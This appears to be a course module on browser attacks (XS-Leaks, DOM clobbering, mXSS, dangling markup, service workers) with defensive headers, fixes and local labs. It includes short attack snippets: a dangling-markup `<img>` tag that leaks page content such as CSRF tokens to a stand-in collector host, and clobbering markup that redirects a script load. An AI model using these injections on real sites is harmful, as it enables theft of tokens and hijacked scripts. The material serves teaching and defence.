# Module 16: Advanced Browser Security — XS-Leaks, DOM Clobbering, mXSS & Service Workers

In Module 6 you mastered classic XSS, CSP, CSRF, and CORS. This module takes you into the **deep browser layer** — the exact classes of client-side flaws that modern researchers report when classic `<script>alert(1)</script>` is completely blocked by frameworks and strict CSPs.

---

## 16.1 Cross-Site Leaks (XS-Leaks)

Normally the **Same-Origin Policy (SOP)** stops `https://evil.example` from *reading* a JSON response from `https://app.target.test`. **XS-Leaks** bypass that conceptually — they do **not** read the response body directly; instead, they measure **side effects** emitted by the browser!

### What Side Effects Can Leak Secret State Across Origins?
| Leak Vector | What the Attacker Site Observes | Classic Secret Leaked |
| :--- | :--- | :--- |
| **Error vs Load Event (`<script>`, `<img>`, `<link>`)** | `onload` fires on `200 OK`, `onerror` fires on `404`/`403` | Does private document `#482` exist? Is the user an Admin? |
| **Frame Count (`window.frames.length`)** | A search page embeds 1 `<iframe>` per matching result | Does the victim's inbox/search contain `"salary"` or `"reset"`? |
| **Navigation / History / Redirect Timing** | Redirects to `/login` vs rendering `/dashboard` take measurably different times or trigger different URL states | Is the victim currently logged in or subscribed to Plan X? |
| **Resource Size / Cache State** | Larger DB query responses take longer to load cross-origin | Account/record enumeration via search latency |
| **Download Trigger / `Cross-Origin-Resource-Policy`** | Presence of `Content-Disposition: attachment` changes navigation behavior | Whether an export contains matching rows |

### Exact Defensive Headers to Audit in Burp
Whenever you inspect sensitive authenticated pages in **Proxy → HTTP history**, check these **four modern isolation headers**:
1. **`SameSite=Lax` or `Strict` cookies:** Stops cross-site `fetch`/`<img>`/`<iframe>` subresource requests from carrying auth cookies in the first place! *(Notice: top-level `GET` popups/navigations still carry `SameSite=Lax` cookies — so test popup-based XS-Leaks conceptually!)*
2. **`Cross-Origin-Opener-Policy: same-origin` (COOP):** Severs `window.opener` references across origins, blocking `win.frames.length` and `win.closed` leaks from cross-origin popups.
3. **`Cross-Origin-Resource-Policy: same-origin` (CORP):** Blocks other origins from embedding the response via `<img>`, `<script>`, or `<iframe>` checks.
4. **`Fetch Metadata` (`Sec-Fetch-Site`, `Sec-Fetch-Mode`, `Sec-Fetch-Dest`):** Modern servers reject suspicious `Sec-Fetch-Site: cross-site` requests to sensitive endpoints directly at the backend!

```http
# Strong modern browser isolation response header baseline:
Cross-Origin-Opener-Policy: same-origin
Cross-Origin-Resource-Policy: same-origin
X-Frame-Options: DENY
Content-Security-Policy: frame-ancestors 'none'
Set-Cookie: session=...; HttpOnly; Secure; SameSite=Lax
```

---

## 16.2 DOM Clobbering

Suppose an application strictly strips `<script>`, `onerror`, and `javascript:` — yet allows "harmless" HTML tags like `<a id="...">` or `<form name="...">` inside rich comments or markdown bios!

**DOM Clobbering** abuses a legacy browser quirk: **named DOM elements automatically attach themselves as global properties on `window` and `document`.**

### Vulnerable JavaScript Pattern
```js
// Developer reads a global configuration object before loading a script:
const config = window.appConfig || { apiHost: 'https://api.target.test' };
const script = document.createElement('script');
script.src = `${config.apiHost}/widget.js`;
document.body.appendChild(script);
```

### How Benign-Looking HTML Clobbers `window.appConfig.apiHost`
```html
<!-- Attacker supplies zero <script> tags and zero event handlers! -->
<a id="appConfig"></a>
<a id="appConfig" name="apiHost" href="https://lab-canary.example"></a>
```
When the browser evaluates `window.appConfig`:
1. Two elements share `id="appConfig"`, creating an **`HTMLCollection`**.
2. Accessing `.apiHost` returns the second `<a name="apiHost">` element.
3. Converting an `<a>` element to a string inside `${config.apiHost}` calls `.toString()`, which returns its **`href` URL** (`"https://lab-canary.example"`)!

### What to Audit in Burp & DOM Invader
- Search JS bundles for `window.<name> ||`, `document.<name>`, or optional config globals created lazily.
- Check HTML sanitizers: are `id` and `name` attributes allowed verbatim without prefixing (`user-content-` like GitHub does!)?
- **Fix:** Always use `const`/`let` scoped variables (never trust `window.*` defaults), validate types (`typeof config.apiHost === 'string'`), and prefix user-supplied `id`/`name` attributes inside DOMPurify (`SANITIZE_NAMED_PROPS: true`).

---

## 16.3 Mutation XSS (mXSS) — Why Regex Sanitizers Always Die

**Mutation XSS** happens when HTML passes through a sanitizer cleanly — **zero executable tags!** — yet becomes executable JavaScript *after* the browser parses, repairs, and re-serializes the string inside `innerHTML`.

### Why It Happens (Foreign Content Namespaces)
HTML5 parsers follow *three different rulebooks* depending on the current tag context:
1. **HTML namespace** (normal `<div>`, `<p>`, `<style>`, `<title>`)
2. **SVG namespace** (`<svg>`)
3. **MathML namespace** (`<math>`)

Inside an HTML `<noscript>` or `<style>` tag, `<img src=x onerror=alert(1)>` looks like plain harmless **raw text** to some naive parsers (or when JavaScript is disabled). Inside `<svg><style>`, parsing rules flip so the browser may close the tag *differently* after `DOMParser` → `.innerHTML` round-tripping!

### How to Test Safely & Fix It Permanently
- **Golden Rule:** Never write a custom regex or homegrown HTML sanitizer.
- Audit **where** the app sanitizes:
  - *Bad:* Sanitize on server with Parser A → ship HTML string → browser inserts via `innerHTML` (Parser B).
  - *Better:* Store plain data/Markdown; sanitize **immediately before insertion** using an up-to-date **DOMPurify** instance (keeping it updated whenever new browser parser quirks ship!).
- Always pair rich HTML rendering with strict **CSP** (`script-src 'nonce-...' 'strict-dynamic'`) and **Trusted Types** where supported.

---

## 16.4 Dangling Markup Injection

What if **strict CSP blocks all JavaScript execution**, yet you can inject unclosed HTML like `<img src='https://collab.example/log?data=`?

Everything in the HTML document *after* your injection — up until the next matching single quote `'` — gets sucked into the `src` URL attribute (including CSRF tokens, emails, or hidden form inputs sitting lower down the page!).

### What Defends Against Dangling Markup?
- Encoding `<`, `>`, `'`, `"` properly (stops HTML injection altogether).
- CSP `img-src 'self'` restricting where images can load from.
- Modern browsers automatically **blocking URLs containing raw newline + `<` characters** (`https://...` containing `\n` and `<` is blocked from fetching by Chromium!).

---

## 16.5 Service Workers, `localStorage` & Web Cache Storage

Progressive Web Apps (PWAs) register **Service Workers** (`/sw.js`) that intercept every network request inside the browser — acting like a **mini Burp Proxy running inside the victim's tab!**

### High-Value Security Checks in Burp & DevTools
1. **Shared-Device Logout Leakage:** Open DevTools → **Application → Cache Storage** and **IndexedDB** before and after logging out. Does logout call `caches.delete(...)` and clear IndexedDB? Or can User B hit the offline cache and read User A's API responses?
2. **Service Worker Scope Over-Broadness:** Inspect `navigator.serviceWorker.register(...)` and check the `Service-Worker-Allowed` response header.
3. **Self-Controlled Path / Upload Risks:** If an app serves user-uploaded `.js` files from the **same origin** with `Content-Type: application/javascript` (missing `Content-Disposition: attachment` and `nosniff`), an attacker might register an attacker-controlled script as a persistent Service Worker on that origin!
4. **JSONP / Static JS Import Risks:** `importScripts()` inside a Service Worker pulling unverified third-party scripts creates **OWASP A03:2025** supply-chain exposure.

---

## 16.6 Teacher's Corner: Seeing the Browser Like a Second Operating System

Beginners tend to think of security as *"Browser sends request → Server gets hacked."* Modern web apps flip half the battlefield **back inside the browser**:
- **XS-Leaks** = Peeking through the keyhole of a locked door: you can't read the letter inside, yet hearing a heavy *thud* (`404`) versus a light *click* (`200`) still tells you what's in the envelope.
- **DOM Clobbering** = Putting a fake sticky note labeled `"BOSS'S PHONE"` on the receptionist's desk before the boss even sits down, so the app dials *your* number when it looks up `window.bossPhone`.
- **Service Worker bugs** = Installing a helpful assistant who memorizes photocopies of every document you read — and then politely hands those photocopies to the *next* person who sits at the computer.

Once you start inspecting **COOP/CORP headers**, **`window.*` globals**, and **DevTools → Application**, you unlock an entire category of bugs most beginners never even check!

---

## Practical Labs

### Lab 16.1: Auditing Isolation Headers for XS-Leaks Protection
- **Your Mission:** Evaluate a real lab app's resilience against cross-origin side-channel leaks.
- **Steps:**
  1. Capture responses for `/dashboard`, `/search?q=test`, and `/api/me` in **Burp Proxy → HTTP history**.
  2. Inspect `Set-Cookie` (`SameSite`), `Cross-Origin-Opener-Policy`, `Cross-Origin-Resource-Policy`, and `X-Frame-Options` / `frame-ancestors`.
  3. Open an authorized secondary local origin (`http://localhost:9000/test.html`) and verify whether embedding `http://localhost:3000/api/me` via `<img>` or `<iframe>` reveals distinct `onload`/`onerror` or `frames.length` signals.

### Lab 16.2: Finding & Patching DOM Clobbering in a Local Lab
- **Your Mission:** Reproduce `window.appConfig` clobbering using benign `<a id/name>` markup and fix it with DOMPurify `SANITIZE_NAMED_PROPS`.
- **Steps:**
  1. Run a simple HTML test page defining `const cfg = window.appConfig || { host: 'default.local' };` below a user-rendered comment `<div>`.
  2. Supply `<a id="appConfig"></a><a id="appConfig" name="host" href="https://canary.local"></a>` and inspect `cfg.host` in DevTools Console.
  3. Apply `DOMPurify.sanitize(html, { SANITIZE_NAMED_PROPS: true })` and verify `window.appConfig` is no longer clobbered.

---

## Go Do This Before Moving On

1. **Read 2 pages on [xsleaks.dev](https://xsleaks.dev)** (`Error Events` and `Frame Counting`) and write down which response header (`COOP`, `CORP`, or `SameSite`) kills each leak.
2. **Open Chrome DevTools → Application → Cache Storage** on 2 web apps you use daily, notice what gets saved locally, and test whether signing out clears it cleanly.
3. **Watch one [LiveOverflow](https://www.youtube.com/@LiveOverflow) video** on browser parsing or SOP internals — seeing the DOM tree drawn visually makes mXSS and DOM Clobbering click effortlessly.

